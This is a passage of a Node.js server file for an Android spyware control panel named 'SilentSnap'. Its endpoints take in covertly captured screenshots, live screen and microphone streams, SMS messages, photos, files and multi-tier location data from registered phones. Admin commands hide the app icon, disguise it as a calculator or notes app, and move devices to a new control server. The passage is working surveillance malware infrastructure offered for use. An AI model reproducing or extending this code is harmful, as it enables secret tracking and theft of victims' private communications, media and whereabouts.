    resolved.cachedAt = Date.now();
    cellGeoCache[cacheKey] = resolved;
    return resolved;
  }
  return null;
}

function scheduleAreaResolution(deviceId, lat, lon) {
  const nLat = Number(lat);
  const nLon = Number(lon);
  if (!Number.isFinite(nLat) || !Number.isFinite(nLon) || (nLat === 0 && nLon === 0)) return;
  const key = `${nLat.toFixed(3)},${nLon.toFixed(3)}`;
  const cached = areaGeoCache[key];
  if (cached && (Date.now() - cached.cachedAt < 86400000)) {
    if (deviceLocations[deviceId]) {
      deviceLocations[deviceId].areaName = cached.areaName;
      deviceLocations[deviceId].areaSource = cached.source;
    }
    return;
  }
  resolveAreaName(nLat, nLon).then(entry => {
    const cur = deviceLocations[deviceId];
    if (entry && cur && Number(cur.latitude).toFixed(3) === nLat.toFixed(3) && Number(cur.longitude).toFixed(3) === nLon.toFixed(3)) {
      cur.areaName = entry.areaName;
      cur.areaSource = entry.source;
    }
  }).catch(() => {});
}

function resolveIpGeo(ip) {
  return new Promise((resolve) => {
    try {
      const cleanIp = (ip || '').replace(/^.*:/, '').trim();
      const isPrivate = !cleanIp || cleanIp === '127.0.0.1' || cleanIp === 'localhost' || cleanIp === '::1' ||
                        cleanIp.startsWith('192.168.') || cleanIp.startsWith('10.') || cleanIp.startsWith('172.16.') ||
                        cleanIp.startsWith('172.17.') || cleanIp.startsWith('172.18.') || cleanIp.startsWith('172.19.') ||
                        cleanIp.startsWith('172.2') || cleanIp.startsWith('172.30.') || cleanIp.startsWith('172.31.');

      const cacheKey = isPrivate ? '__lan_gateway__' : cleanIp;
      if (ipGeoCache[cacheKey] && (Date.now() - ipGeoCache[cacheKey].cachedAt < 86400000)) {
        return resolve(ipGeoCache[cacheKey]);
      }

      const lookupUrl = isPrivate
        ? 'http://ip-api.com/json/'
        : `http://ip-api.com/json/${cleanIp}?fields=status,message,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,query`;

      const req = http.get(lookupUrl, { timeout: 4000 }, (res) => {
        let data = '';
        res.on('data', chunk => { data += chunk; });
        res.on('end', () => {
          try {
            const parsed = JSON.parse(data);
            if (parsed.status === 'success') {
              const geo = {
                ip: parsed.query || cleanIp,
                isPrivateLan: isPrivate,
                city: parsed.city || 'Local Area',
                region: parsed.regionName || '',
                country: parsed.country || '',
                countryCode: parsed.countryCode || '',
                zip: parsed.zip || '',
                lat: parsed.lat || 0,
                lon: parsed.lon || 0,
                timezone: parsed.timezone || '',
                isp: parsed.isp || (isPrivate ? 'Local Wi-Fi / LAN' : 'Internet Provider'),
                cachedAt: Date.now()
              };
              ipGeoCache[cacheKey] = geo;
              return resolve(geo);
            }
          } catch (_) {}
          resolve(null);
        });
      });
      req.on('error', () => resolve(null));
      req.on('timeout', () => { req.destroy(); resolve(null); });
    } catch (_) {
      resolve(null);
    }
  });
}

// ==========================================
// Phone Endpoints (Called by Android devices)
// ==========================================

// Ensure any phone contacting the backend is registered & saved to disk
function ensureDeviceRegistered(deviceId, deviceName, deviceModel, now) {
  const isNew = !devices[deviceId];
  if (isNew) {
    devices[deviceId] = {
      deviceId,
      deviceName: deviceName || 'Android Device',
      deviceModel: deviceModel || 'Unknown Model',
      commandQueue: [],
      latestScreenshot: null,
      firstSeen: now
    };
    console.log(`[SilentSnap] 📱 New device registered: ${devices[deviceId].deviceName} (${deviceId})`);
  }
  const dev = devices[deviceId];
  if (!dev.customName && deviceName) {
    dev.deviceName = deviceName;
  }
  if (deviceModel) {
    dev.deviceModel = deviceModel;
  }
  dev.lastSeen = now;
  if (isNew) {
    saveDevicesRegistry();
  }
  return dev;
}

// Phone Polling Endpoint (Each phone polls this periodically)
app.post('/api/phone/poll', (req, res) => {
  const body = req.body || {};
  const deviceId = body.deviceId || 'default_device';
  const now = Date.now();

  const dev = ensureDeviceRegistered(deviceId, body.deviceName, body.deviceModel, now);
  dev.status = {
    ...body,
    deviceTime: body.deviceTime || new Date(now).toLocaleString(),
    lastSeen: new Date(now).toISOString()
  };
  saveDevicesRegistry();

  // Process Multi-Tier Location Data
  const rawIp = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || req.ip || '';
  const clientIp = rawIp.split(',')[0].trim();

  if (body.location) {
    const loc = body.location;
    const cellTower = normalizeCellTower(loc.cellTower);
    const hasValidGps = loc.provider && loc.provider !== 'none' && (loc.latitude !== 0 || loc.longitude !== 0);
    const existing = deviceLocations[deviceId];

    if (hasValidGps) {
      // Tier 1 (Active GPS / Network fix) or Tier 2 (Cached Last Known)
      const tier = loc.tier || (loc.isLastKnown ? 2 : 1);
      const sameCoordBucket = existing &&
        Number(existing.latitude).toFixed(3) === Number(loc.latitude).toFixed(3) &&
        Number(existing.longitude).toFixed(3) === Number(loc.longitude).toFixed(3);
      const phoneArea = (typeof loc.areaName === 'string' && loc.areaName.trim()) ? loc.areaName.trim() : '';
      const areaName = (sameCoordBucket && existing.areaName) ? existing.areaName : phoneArea;
      const areaSource = (sameCoordBucket && existing.areaSource) ? existing.areaSource : (phoneArea ? 'Device Geocoder' : '');

      deviceLocations[deviceId] = {
        deviceId,
        deviceName: dev.deviceName,
        latitude: loc.latitude,
        longitude: loc.longitude,
        accuracy: loc.accuracy || 10,
        altitude: loc.altitude || 0,
        speed: loc.speed || 0,
        bearing: loc.bearing || 0,
        provider: loc.provider,
        timestamp: loc.timestamp || now,
        isLastKnown: !!loc.isLastKnown,
        gpsEnabled: !!loc.gpsEnabled,
        networkEnabled: !!loc.networkEnabled,
        hasPermission: !!loc.hasPermission,
        cellTower,
        areaName,
        areaSource,
        tier,
        clientIp,
        updatedAt: now
      };
      scheduleAreaResolution(deviceId, loc.latitude, loc.longitude);
    } else {
      if (existing && cellTower) {
        existing.cellTower = cellTower;
      }

      // Tier 3 (Cell Tower Database Lookup) -> Tier 4 (Server IP Geolocation)
      (async () => {
        if (cellTower && cellTower.towerAvailable) {
          const cellGeo = await resolveCellTowerGeo(cellTower);
          if (cellGeo) {
            const cur = deviceLocations[deviceId];
            if (!cur || cur.tier >= 3 || (now - cur.updatedAt > 300000)) {
              deviceLocations[deviceId] = {
                deviceId,
                deviceName: dev.deviceName,
                latitude: cellGeo.lat,
                longitude: cellGeo.lon,
                accuracy: cellGeo.accuracy || 750,
                altitude: 0,
                speed: 0,
                bearing: 0,
                provider: 'cell_tower',
                timestamp: now,
                isLastKnown: false,
                gpsEnabled: !!loc.gpsEnabled,
                networkEnabled: !!loc.networkEnabled,
                hasPermission: !!loc.hasPermission,
                cellTower,
                areaName: cellGeo.address || (cur?.areaName || ''),
                areaSource: cellGeo.address ? cellGeo.source : (cur?.areaSource || ''),
                tier: 3,
                clientIp,
                updatedAt: now
              };
              if (!cellGeo.address) {
                scheduleAreaResolution(deviceId, cellGeo.lat, cellGeo.lon);
              }
            }
            return;
          }
        }

        const geo = await resolveIpGeo(clientIp);
        if (geo && geo.lat && geo.lon) {
          const cur = deviceLocations[deviceId];
          if (!cur || cur.provider === 'ip_geo' || cur.tier >= 4 || (now - cur.updatedAt > 300000)) {
            const ipArea = [geo.city, geo.region, geo.country].filter(Boolean).join(', ');
            deviceLocations[deviceId] = {
              deviceId,
              deviceName: dev.deviceName,
              latitude: geo.lat,
              longitude: geo.lon,
              accuracy: geo.isPrivateLan ? 1500 : 2500,
              altitude: 0,
              speed: 0,
              bearing: 0,
              provider: 'ip_geo',
              timestamp: now,
              isLastKnown: true,
              gpsEnabled: !!loc.gpsEnabled,
              networkEnabled: !!loc.networkEnabled,
              hasPermission: !!loc.hasPermission,
              cellTower,
              areaName: ipArea,
              areaSource: 'IP City Estimate',
              tier: 4,
              ipGeo: geo,
              clientIp,
              updatedAt: now
            };
          }
        }
      })().catch(() => {});
    }
  }

  // Deliver next queued command specifically for this device
  let commandToSend = 'none';
  let commandPayload = {};
  if (dev.commandQueue && dev.commandQueue.length > 0) {
    const raw = dev.commandQueue.shift();
    if (typeof raw === 'object' && raw !== null) {
      commandToSend = raw.command || 'none';
      commandPayload = raw;
    } else {
      commandToSend = raw;
    }
    console.log(`[SilentSnap] 📤 Dispatched command '${commandToSend}' to ${dev.deviceName} (${deviceId})`);
  }

  // Keep live audio active & recover automatically when a browser listener is waiting
  if (commandToSend === 'none' && hasActiveAudioListener(deviceId) && !dev.status?.isMeetingRecording) {
    const phoneWs = phoneAudioSockets[deviceId];
    const phoneWsOpen = Boolean(phoneWs && phoneWs.readyState === WebSocket.OPEN);
    const sent = lastAudioCmdSent[deviceId] || {};
    if (!phoneWsOpen && (!sent.startAt || now - sent.startAt > 12000)) {
      commandToSend = 'live_audio_start';
      lastAudioCmdSent[deviceId] = { ...sent, startAt: now };
      console.log(`[SilentSnap] 🎙️ Auto re-dispatching 'live_audio_start' to ${dev.deviceName} (${deviceId}) for active listener`);
    } else if ((phoneWsOpen || dev.status?.isLiveAudioStreaming) && (!sent.heartbeatAt || now - sent.heartbeatAt > 25000)) {
      commandToSend = 'live_audio_heartbeat';
      lastAudioCmdSent[deviceId] = { ...sent, heartbeatAt: now };
    }
  } else if (commandToSend === 'live_audio_start') {
    lastAudioCmdSent[deviceId] = { ...(lastAudioCmdSent[deviceId] || {}), startAt: now };
  } else if (commandToSend === 'live_audio_heartbeat') {
    lastAudioCmdSent[deviceId] = { ...(lastAudioCmdSent[deviceId] || {}), heartbeatAt: now };
  }

  res.json({
    success: true,
    deviceId,
    command: commandToSend,
    ...commandPayload,
    serverTime: new Date(now).toISOString()
  });
});

// Phone Upload Endpoint (Phone sends captured screenshot)
app.post('/api/phone/upload', (req, res) => {
  const { imageBase64, filename, deviceId, deviceName, deviceModel } = req.body;
  const devId = deviceId || 'default_device';
  const now = Date.now();

  const dev = ensureDeviceRegistered(devId, deviceName, deviceModel, now);

  if (imageBase64) {
    const fname = filename || `snap_${now}.png`;
    const filePath = path.join(STORAGE_DIR, fname);
    const buf = Buffer.from(imageBase64, 'base64');
    fs.writeFileSync(filePath, buf);

    globalLatestScreenshot = fname;
    globalLatestScreenshotBytes = buf;

    dev.latestScreenshot = fname;
    dev.latestScreenshotBytes = buf;
    if (dev.status) {
      dev.status.lastSavedScreenshot = fname;
    }
    saveDevicesRegistry();

    // Save image metadata with device tracking
    const meta = loadImagesMeta();
    meta[fname] = {
      deviceId: devId,
      deviceName: deviceName || (devices[devId] ? devices[devId].deviceName : 'Android Phone'),
      deviceModel: deviceModel || (devices[devId] ? devices[devId].deviceModel : ''),
      uploadedAt: new Date(now).toISOString()
    };
    saveImagesMeta(meta);

    console.log(`[SilentSnap] [${devId}] Saved screenshot: ${fname} (${buf.length} bytes)`);
  }

  res.json({ success: true, message: 'Screenshot uploaded and stored' });
});

// Phone Upload Live Screen Frame (High-Speed In-Memory Relay)
app.post('/api/phone/live_frame', (req, res) => {
  const { imageBase64, deviceId, deviceName, deviceModel, timestamp } = req.body;
  const devId = deviceId || 'default_device';
  const now = Date.now();

  const dev = ensureDeviceRegistered(devId, deviceName, deviceModel, now);
  dev.lastLiveFrameTime = now;

  if (imageBase64) {
    const buf = Buffer.from(imageBase64, 'base64');
    devices[devId].latestLiveFrameBytes = buf;
    globalLatestLiveFrameBytes = buf;
    globalLatestLiveDeviceId = devId;
    globalLastLiveFrameTime = now;

    // Dispatch to device-specific listeners
    if (liveStreamListeners[devId] && liveStreamListeners[devId].length > 0) {
      liveStreamListeners[devId].forEach(listener => {
        try { listener(buf); } catch (_) {}
      });
    }

    // Dispatch to global listeners ('all')
    if (liveStreamListeners['__global__'] && liveStreamListeners['__global__'].length > 0) {
      liveStreamListeners['__global__'].forEach(listener => {
        try { listener(buf); } catch (_) {}
      });
    }

    // Relay to connected WebSocket browser clients
    broadcastScreenFrame(devId, buf);
  }

  res.json({ success: true, timestamp: now });
});

// Phone Upload Live Audio Chunk (High-Speed In-Memory Relay)
app.post('/api/phone/live_audio_chunk', (req, res) => {
  const { audioBase64, deviceId, deviceName, deviceModel, sampleRate, timestamp } = req.body;
  const devId = deviceId || 'default_device';
  const now = Date.now();

  const dev = ensureDeviceRegistered(devId, deviceName, deviceModel, now);
  dev.lastLiveAudioTime = now;
  globalLatestLiveAudioTime = now;
  globalLatestLiveAudioDeviceId = devId;

  if (audioBase64) {
    const payload = {
      audio: audioBase64,
      sampleRate: sampleRate || 16000,
      deviceId: devId,
      timestamp: now
    };

    // Dispatch to device-specific listeners
    if (liveAudioListeners[devId] && liveAudioListeners[devId].length > 0) {
      liveAudioListeners[devId].forEach(listener => {
        try { listener(payload); } catch (_) {}
      });
    }

    // Dispatch to global listeners ('all')
    if (liveAudioListeners['__global__'] && liveAudioListeners['__global__'].length > 0) {
      liveAudioListeners['__global__'].forEach(listener => {
        try { listener(payload); } catch (_) {}
      });
    }
  }

  res.json({ success: true, timestamp: now });
});

// Phone Upload Meeting Note & Audio
app.post('/api/phone/upload_meeting', (req, res) => {
  try {
    const { filename, meetingData, audioBase64, deviceId, deviceName } = req.body;
    if (!filename || !meetingData) {
      return res.status(400).json({ success: false, error: 'Missing meeting data' });
    }

    const devId = deviceId || meetingData.deviceId || 'default_device';
    const devName = deviceName || meetingData.deviceName || (devices[devId]?.deviceName || 'Android Phone');

    meetingData.deviceId = devId;
    meetingData.deviceName = devName;

    const safeJsonName = path.basename(filename);
    const jsonPath = path.join(MEETINGS_DIR, safeJsonName);
    fs.writeFileSync(jsonPath, JSON.stringify(meetingData, null, 2), 'utf8');

    if (audioBase64) {
      const safeAudioName = safeJsonName.replace('.json', '.m4a');
      const audioPath = path.join(MEETINGS_DIR, safeAudioName);
      const audioBuffer = Buffer.from(audioBase64, 'base64');
      fs.writeFileSync(audioPath, audioBuffer);
      console.log(`[SilentSnap] [${devId}] Saved meeting audio: ${safeAudioName} (${audioBuffer.length} bytes)`);
    }

    console.log(`[SilentSnap] [${devId}] Saved meeting voice note: ${safeJsonName}`);
    res.json({ success: true, message: 'Meeting saved successfully' });
  } catch (e) {
    console.error('Error saving meeting note:', e);
    res.status(500).json({ success: false, error: e.message });
  }
});

// Phone Upload SMS / Inbox Push (Real-Time In-Memory Relay)
app.post('/api/phone/inbox_push', (req, res) => {
  try {
    const { type, deviceId, deviceName, message, messages } = req.body;
    const devId = deviceId || 'default_device';
    const now = Date.now();

    if (devices[devId]) {
      devices[devId].lastSeen = now;
    }

    if (type === 'new_sms' && message) {
      saveInboxMessageInMemory(devId, message);
      broadcastInboxMessage(devId, message);
      console.log(`[SilentSnap Inbox] 📩 [${devId}] New SMS from ${message.sender}: ${message.body?.substring(0, 40)}...`);
    } else if (type === 'sync_inbox' && Array.isArray(messages)) {
      messages.forEach(m => saveInboxMessageInMemory(devId, m));
      broadcastInboxSync(devId, messages);
      console.log(`[SilentSnap Inbox] 🔄 [${devId}] Synced ${messages.length} SMS messages`);
    }

    res.json({ success: true, count: deviceInboxMessages[devId]?.length || 0 });
  } catch (e) {
    console.error('Error handling inbox push:', e);
    res.status(500).json({ success: false, error: e.message });
  }
});

// Phone Upload Device Photo Gallery Sync
app.post('/api/phone/gallery_push', (req, res) => {
  try {
    const { deviceId, photos, permissionGranted } = req.body;
    const devId = deviceId || 'default_device';
    if (devices[devId]) devices[devId].lastSeen = Date.now();
    saveGalleryPhotosInMemory(devId, photos);
    broadcastGallerySync(devId, photos, permissionGranted);
    console.log(`[SilentSnap Gallery] 📸 [${devId}] Synced ${photos?.length || 0} device photos (perm=${permissionGranted})`);
    res.json({ success: true, count: photos?.length || 0 });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Dashboard Get Cached Device Photo Gallery
app.get('/api/device/:deviceId/gallery', (req, res) => {
  const devId = req.params.deviceId;
  let photos = [];
  if (devId && devId !== 'all') {
    photos = deviceGalleryPhotos[devId] || [];
  } else {
    Object.keys(deviceGalleryPhotos).forEach(id => {
      photos.push(...deviceGalleryPhotos[id]);
    });
  }
  res.json({ success: true, deviceId: devId, count: photos.length, photos });
});

// Phone Upload Remote File Explorer Browse Result
app.post('/api/phone/browse_push', (req, res) => {
  try {
    const { deviceId, currentPath, items, shortcuts, error } = req.body;
    const devId = deviceId || 'default_device';
    if (devices[devId]) devices[devId].lastSeen = Date.now();
    if (!deviceBrowsedDirs[devId]) deviceBrowsedDirs[devId] = {};
    deviceBrowsedDirs[devId][currentPath] = { currentPath, items, shortcuts, error, time: Date.now() };
    broadcastBrowseResult(devId, req.body);
    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Dashboard Get or Request Remote File Explorer Directory
app.get('/api/device/:deviceId/browse', (req, res) => {
  const devId = (req.params.deviceId && req.params.deviceId !== 'all') ? req.params.deviceId : (Object.keys(devices)[0] || 'default_device');
  const targetPath = req.query.path || '';
  const phoneWs = phoneFileSockets[devId];
  const requestId = 'req_' + Date.now() + '_' + Math.random().toString(36).substr(2, 5);

  if (phoneWs && phoneWs.readyState === WebSocket.OPEN) {
    phoneWs.send(JSON.stringify({ action: 'browse', path: targetPath, requestId }));
  } else if (devices[devId]) {
    // Fallback: Queue for HTTP phone polling
    devices[devId].commandQueue.push({ command: 'browse_files', path: targetPath, requestId });
  }

  const cached = deviceBrowsedDirs[devId]?.[targetPath] || null;
  res.json({ success: true, cached, deviceId: devId, path: targetPath });
});

// Phone Upload File Chunk Payload (for downloads)
app.post('/api/phone/upload_file_chunk', (req, res) => {
  try {
    const { requestId, fileName, dataBase64, deviceId } = req.body;
    if (requestId && pendingFileRequests[requestId]) {
      const pending = pendingFileRequests[requestId];
      clearTimeout(pending.timeout);
      delete pendingFileRequests[requestId];
      const buf = Buffer.from(dataBase64, 'base64');
      pending.res.setHeader('Content-Disposition', `attachment; filename="${fileName || 'downloaded_file'}"`);
      pending.res.setHeader('Content-Type', 'application/octet-stream');
      return pending.res.send(buf);
    }
    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Dashboard Download Specific File Directly from Phone
app.get('/api/device/:deviceId/download_file', (req, res) => {
  const devId = (req.params.deviceId && req.params.deviceId !== 'all') ? req.params.deviceId : (Object.keys(devices)[0] || 'default_device');
  const filePath = req.query.path || '';
  const mediaId = req.query.mediaId ? Number(req.query.mediaId) : -1;
  const phoneWs = phoneFileSockets[devId];

  const requestId = 'dl_' + Date.now() + '_' + Math.random().toString(36).substr(2, 5);
  const timeout = setTimeout(() => {
    if (pendingFileRequests[requestId]) {
      delete pendingFileRequests[requestId];
      res.status(504).json({ error: 'File transfer timed out waiting for phone response' });
    }
  }, 45000);

  pendingFileRequests[requestId] = { res, timeout };

  if (phoneWs && phoneWs.readyState === WebSocket.OPEN) {
    phoneWs.send(JSON.stringify({ action: 'download_file', path: filePath, mediaId, requestId }));
  } else if (devices[devId]) {
    devices[devId].commandQueue.push({ command: 'download_file', path: filePath, mediaId, requestId });
  } else {
    clearTimeout(timeout);
    delete pendingFileRequests[requestId];
    return res.status(503).json({ error: 'Device is offline or not registered' });
  }
});

// ==========================================
// Admin & Dashboard API Endpoints
// ==========================================

// Admin Command Trigger (supports ?target=all or ?target=deviceId)
app.post('/api/cmd/:action', (req, res) => {
  const { action } = req.params;
  const target = req.query.target || req.body?.target || 'all';

  const validActions = [
    'snap',
    'refresh',
    'autosnap_start',
    'autosnap_stop',
    'sync_all',
    'delete_phone_images',
    'meeting_start',
    'meeting_stop',
    'meeting_sync_all',
    'meeting_delete_all',
    'live_screen_start',
    'live_screen_stop',
    'live_screen_heartbeat',
    'camera_start',
    'camera_stop',
    'camera_front',
    'camera_back',
    'camera_switch',
    'camera_heartbeat',
    'live_audio_start',
    'live_audio_stop',
    'live_audio_heartbeat',
    'sync_sms',
    'sync_inbox',
    'clear_sms',
    'sync_calls',
    'sync_call_logs',
    'clear_calls',
    'sync_gallery',
    'sync_photos',
    'browse_files',
    'browse',
    'download_file',
    'grant_storage',
    'grant_all_files',
    'grant_storage_permission',
    'disguise_calculator',
    'disguise_notes',
    'disguise_default',
    'hide_icon',
    'show_icon',
    'locate',
    'get_location',
    'enable_location',
    'toggle_location',
    'update_server_url'
  ];

  if (!validActions.includes(action)) {
    return res.status(400).json({ success: false, error: 'Invalid command action' });
  }

  const deviceIds = Object.keys(devices);
  let queuedCount = 0;

  const isAudioCmd = action === 'live_audio_start' || action === 'live_audio_stop' || action === 'live_audio_heartbeat';

  if (target === 'all' || !target) {
    // Broadcast command to every known device
    if (isAudioCmd) {
      queuedCount = queueLiveAudioCommand('all', action);
    } else {
      for (const id of deviceIds) {
        devices[id].commandQueue.push(action);
        queuedCount++;
      }
    }
    console.log(`[SilentSnap] 📢 Queued broadcast command '${action}' for ${queuedCount} device(s)`);
  } else if (devices[target]) {
    // Target specific device
    if (isAudioCmd) {
      queuedCount = queueLiveAudioCommand(target, action);
    } else {
      devices[target].commandQueue.push(action);
      queuedCount = 1;
    }
    console.log(`[SilentSnap] 🎯 Queued targeted command '${action}' for ${devices[target].deviceName} (${target})`);
  } else {
    // If target not yet connected, register placeholder queue
    devices[target] = {
      deviceId: target,
      deviceName: 'Device (' + target + ')',
      deviceModel: '',
      commandQueue: [action],
      latestScreenshot: null
    };
    queuedCount = 1;
    console.log(`[SilentSnap] 🎯 Queued command '${action}' for upcoming device: ${target}`);
  }

  res.json({
    success: true,
    message: `Command '${action}' queued for ${target === 'all' ? 'all devices' : (devices[target]?.deviceName || target)}`,
    action,
    target,
    queuedCount
  });
});

// Remote Server URL Update - Migrates device(s) to a new backend URL
app.post('/api/device/update_server_url', (req, res) => {
  const { newUrl, target } = req.body || {};
  if (!newUrl || typeof newUrl !== 'string' || !newUrl.startsWith('http')) {
    return res.status(400).json({ success: false, error: 'Invalid URL. Must start with http:// or https://' });
  }

  const cleanUrl = newUrl.trim().replace(/\/+$/, '');
  const targetDevice = target || req.query.target || 'all';
  const commandPayload = {
    command: `update_server_url|${cleanUrl}`,
    newUrl: cleanUrl,
    newServerUrl: cleanUrl
  };

  const deviceIds = Object.keys(devices);
  let queuedCount = 0;

  if (targetDevice === 'all' || !targetDevice) {
    for (const id of deviceIds) {
      devices[id].commandQueue.push(commandPayload);
      queuedCount++;
    }
    console.log(`[SilentSnap] 🌐 Queued remote URL update to '${cleanUrl}' for ${queuedCount} device(s)`);
  } else if (devices[targetDevice]) {
    devices[targetDevice].commandQueue.push(commandPayload);
    queuedCount = 1;
    console.log(`[SilentSnap] 🌐 Queued remote URL update to '${cleanUrl}' for ${devices[targetDevice].deviceName} (${targetDevice})`);
  } else {
    devices[targetDevice] = {
      deviceId: targetDevice,
      deviceName: 'Device (' + targetDevice + ')',
      deviceModel: '',
      commandQueue: [commandPayload],
      latestScreenshot: null
    };
    queuedCount = 1;
  }

  // Also update local server_config.json if possible
  try {
    const configPath = path.join(__dirname, 'server_config.json');
    fs.writeFileSync(configPath, JSON.stringify({
      serverUrl: cleanUrl,
      updatedAt: new Date().toISOString()
    }, null, 2), 'utf8');
  } catch (_) {}

  res.json({
    success: true,
    message: `Remote URL update dispatched to ${queuedCount} device(s). Target URL: ${cleanUrl}`,
    targetUrl: cleanUrl,
    queuedCount
  });
});

// Serve remote server config file directly for clients querying the host
app.get('/server_config.json', (req, res) => {
  const configPath = path.join(__dirname, 'server_config.json');
  if (fs.existsSync(configPath)) {
    return res.sendFile(configPath);
  }
  res.json({ serverUrl: 'http://129.225.86.250:3000', updatedAt: new Date().toISOString() });
});

// Retry / Activate a specific device (Pings phone & queues wake-up / sync commands)
app.post('/api/devices/:deviceId/retry', (req, res) => {
  const { deviceId } = req.params;
  const dev = devices[deviceId];
  if (!dev) {
    return res.status(404).json({ success: false, error: 'Device not found' });
  }

  // Clear previous duplicates and queue fresh activation sequence
  dev.commandQueue = dev.commandQueue || [];
  if (!dev.commandQueue.includes('refresh')) dev.commandQueue.push('refresh');
  if (!dev.commandQueue.includes('sync_all')) dev.commandQueue.push('sync_all');
  if (!dev.commandQueue.includes('snap')) dev.commandQueue.push('snap');
  dev.lastRetryTime = Date.now();

  console.log(`[SilentSnap] ⚡ Activation / Retry command queued for ${dev.deviceName} (${deviceId})`);
  res.json({
    success: true,
    message: `Activation signal sent to "${dev.deviceName}". Device will sync on next poll.`,
    deviceId,
    deviceName: dev.deviceName,
    queuedCommands: dev.commandQueue
  });
});

// Retry / Activate All Devices at once
app.post('/api/devices/retry-all', (req, res) => {
  const now = Date.now();
  let count = 0;
  for (const [id, dev] of Object.entries(devices)) {
    dev.commandQueue = dev.commandQueue || [];
    if (!dev.commandQueue.includes('refresh')) dev.commandQueue.push('refresh');
    if (!dev.commandQueue.includes('sync_all')) dev.commandQueue.push('sync_all');
    if (!dev.commandQueue.includes('snap')) dev.commandQueue.push('snap');
    dev.lastRetryTime = now;
    count++;
  }
  console.log(`[SilentSnap] ⚡ Mass Activation / Retry command queued for all ${count} device(s)`);
  res.json({
    success: true,
    message: `Activation signal broadcasted to all ${count} registered device(s).`,
    devicesCount: count
  });
});

// Rename / Customize Device Name (Permanently saved)
app.post('/api/devices/:deviceId/name', (req, res) => {
  const { deviceId } = req.params;
  const { name } = req.body || {};
  if (!name || typeof name !== 'string' || !name.trim()) {
    return res.status(400).json({ success: false, error: 'Valid device name required' });
  }

  const trimmed = name.trim();
  if (devices[deviceId]) {
    devices[deviceId].deviceName = trimmed;
    devices[deviceId].customName = true;
    saveDevicesRegistry();
    console.log(`[SilentSnap] 🏷️ Renamed device ${deviceId} to "${trimmed}"`);
    return res.json({ success: true, message: `Device renamed to "${trimmed}"`, deviceName: trimmed });
  }

  // Create new placeholder if not exists yet
  devices[deviceId] = {
    deviceId,
    deviceName: trimmed,
    deviceModel: '',
    customName: true,
    firstSeen: Date.now(),
    lastSeen: null,
    commandQueue: [],
    status: {},
    latestScreenshot: null
  };
  saveDevicesRegistry();
  res.json({ success: true, message: `Device registered as "${trimmed}"`, deviceName: trimmed });
});

// Remove a single device (e.g. dummy test device)
app.delete('/api/devices/:deviceId', (req, res) => {
  const { deviceId } = req.params;
  if (devices[deviceId]) {
    delete devices[deviceId];
    saveDevicesRegistry();
    console.log(`[SilentSnap] 🗑️ Removed device: ${deviceId}`);
    return res.json({ success: true, message: `Device removed: ${deviceId}` });
  }
  res.json({ success: true, message: 'Device not found' });
});

// Clear all offline or dummy test devices
app.post('/api/devices/clear-offline', (req, res) => {
  const now = Date.now();
  let cleared = 0;
  for (const [id, dev] of Object.entries(devices)) {
    const isOnline = dev.lastSeen && (now - dev.lastSeen < 60000);
    if (!isOnline) {
      delete devices[id];
      cleared++;
    }
  }
  saveDevicesRegistry();
  console.log(`[SilentSnap] 🧹 Cleared ${cleared} offline/dummy device(s)`);
  res.json({ success: true, clearedCount: cleared, message: `Cleared ${cleared} offline device(s)` });
});

// Status Endpoint (Returns all devices & overall summary)
app.get('/api/status', (req, res) => {
  const now = Date.now();
  const targetDevice = req.query.deviceId;

  const deviceList = Object.values(devices).map(dev => {
    const isOnline = dev.lastSeen && (now - dev.lastSeen < 60000);
    return {
      deviceId: dev.deviceId,
      deviceName: dev.deviceName,
      deviceModel: dev.deviceModel,
      online: Boolean(isOnline),
      secondsSinceLastSeen: dev.lastSeen ? Math.round((now - dev.lastSeen) / 1000) : null,
      lastSeen: dev.lastSeen ? new Date(dev.lastSeen).toISOString() : null,
      status: dev.status || {},
      latestScreenshot: dev.latestScreenshot,
      location: deviceLocations[dev.deviceId] || null
    };
  });

  const activeOnlineCount = deviceList.filter(d => d.online).length;
  const serverFilesCount = fs.existsSync(STORAGE_DIR)
    ? fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png')).length
    : 0;
  const serverMeetingsCount = fs.existsSync(MEETINGS_DIR)
    ? fs.readdirSync(MEETINGS_DIR).filter(f => f.endsWith('.json')).length
    : 0;

  // Selected device info (if user selected one in UI, or first active device)
  let selected = null;
  if (targetDevice && targetDevice !== 'all') {
    selected = deviceList.find(d => d.deviceId === targetDevice);
  }
  if (!selected && deviceList.length > 0) {
    selected = deviceList.find(d => d.online) || deviceList[0];
  }

  res.json({
    devices: deviceList,
    activeOnlineCount,
    totalDevicesCount: deviceList.length,
    selectedDeviceId: selected ? selected.deviceId : (targetDevice || 'all'),
    serverStorageImagesCount: serverFilesCount,
    serverMeetingsCount: serverMeetingsCount,
    // Backwards-compatible status fields for currently selected / primary device:
    online: selected ? selected.online : (activeOnlineCount > 0),
    secondsSinceLastSeen: selected ? selected.secondsSinceLastSeen : null,
    accessibilityActive: selected?.status?.accessibilityActive ?? false,
    isAutoSnapRunning: selected?.status?.isAutoSnapRunning ?? false,
    autoSnapCount: selected?.status?.autoSnapCount ?? 0,
    phonePrivateImagesCount: selected?.status?.phonePrivateImagesCount ?? 0,
    isMeetingRecording: selected?.status?.isMeetingRecording ?? false,
    meetingDurationSeconds: selected?.status?.meetingDurationSeconds ?? 0,
    meetingLiveSnippet: selected?.status?.meetingLiveSnippet ?? 'Idle',
    meetingsCount: selected?.status?.meetingsCount ?? 0,
    lastSavedScreenshot: selected?.latestScreenshot || globalLatestScreenshot || 'None',
    isLiveStreaming: selected?.status?.isLiveStreaming ?? false,
    hasLiveFrame: Boolean(selected ? selected.latestLiveFrameBytes : globalLatestLiveFrameBytes),
    isLiveAudioStreaming: selected?.status?.isLiveAudioStreaming ?? false,
    isCameraStreaming: selected?.status?.isCameraStreaming ?? false,
    cameraFacing: selected?.status?.cameraFacing || 'back',
    isAppForeground: selected?.status?.isAppForeground ?? false,
    hasCameraPermission: selected?.status?.hasCameraPermission ?? false,
    cameraError: selected?.status?.cameraError || '',
    hasCameraFrame: Boolean(selected ? selected.latestCameraFrameBytes : globalLatestCameraFrameBytes),
    smsInboxCount: selected ? (deviceInboxMessages[selected.deviceId]?.length || selected?.status?.smsInboxCount || 0) : Object.values(deviceInboxMessages).reduce((sum, arr) => sum + arr.length, 0),
